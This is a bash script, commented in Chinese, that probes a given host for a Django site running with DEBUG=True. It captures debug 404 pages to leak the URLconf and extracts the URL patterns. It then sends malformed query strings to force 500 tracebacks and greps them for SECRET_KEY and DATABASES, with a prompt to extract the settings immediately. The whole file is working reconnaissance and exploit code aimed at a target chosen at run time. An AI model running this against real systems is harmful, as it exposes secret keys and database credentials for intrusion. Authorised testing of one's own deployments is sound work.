#!/usr/bin/env bash
# Django DEBUG=True 技术 404 → URLconf 泄露 取证脚本
# 用法: bash django_debug_404.sh host  base   (base 可空，例如 base=cfg)
set -u
HOST="${1:?host}"; BASE="${2:-}"
U="https://${HOST}/${BASE}"; U="${U%/}"
OUT="${OUT:-./dj_debug_404}"; mkdir -p "$OUT"

echo "== 1. 版本指纹 =="
curl -sk --noproxy '*' -m 20 "$U/api/v1/about/" -H 'Accept: application/json' | head -c 500; echo

echo "== 2. 两条未匹配路径（排除单路由特例）=="
for p in "api/" "nope12345"; do
  code=$(curl -sk --noproxy '*' -m 20 -o "$OUT/$(echo "$p" | tr '/' '_').html" \
         -w '%{http_code} %{size_download}' "$U/$p")
  echo "$p -> $code"
done

echo "== 3. 判据 =="
A="$OUT/api_.html"; B="$OUT/nope12345.html"
grep -qi 'Using the URLconf defined in' "$A" && echo "[+] URLconf 泄露"
grep -qi 'DEBUG = True' "$A"               && echo "[+] DEBUG=True 自述"
[ -s "$A" ] && [ -s "$B" ] && echo "[i] 两路径字节：$(wc -c <"$A") / $(wc -c <"$B")"

echo "== 4. 提取 URL pattern =="
# Django 技术页把 pattern 放在 <ol><li> 里，粗提取
python3 - "$A" <<'PY'
import re, sys, html
s = open(sys.argv[1], encoding='utf-8', errors='replace').read()
for m in re.findall(r'<li>(.*?)</li>', s, re.S)[:60]:
    t = html.unescape(re.sub(r'<[^>]+>', '', m)).strip()
    if t:
        print('  ', t)
PY

echo "== 5. 500 探测（拿到 traceback 才算真正见血）=="
for q in "?id[]=1" "?id=99999999999999999999" "?format=zzz"; do
  c=$(curl -sk --noproxy '*' -m 20 -o "$OUT/500$(echo "$q" | tr -cd 'a-z').html" \
      -w '%{http_code}' "$U/api/v1/${q}")
  echo "${q} -> $c"
done
grep -lE 'Traceback|SECRET_KEY|DATABASES' "$OUT"/500*.html 2>/dev/null \
  && echo "[!!] 500 页含敏感配置，立即提取 settings" || echo "[-] 未触发 500 泄露"

echo "done: $OUT"
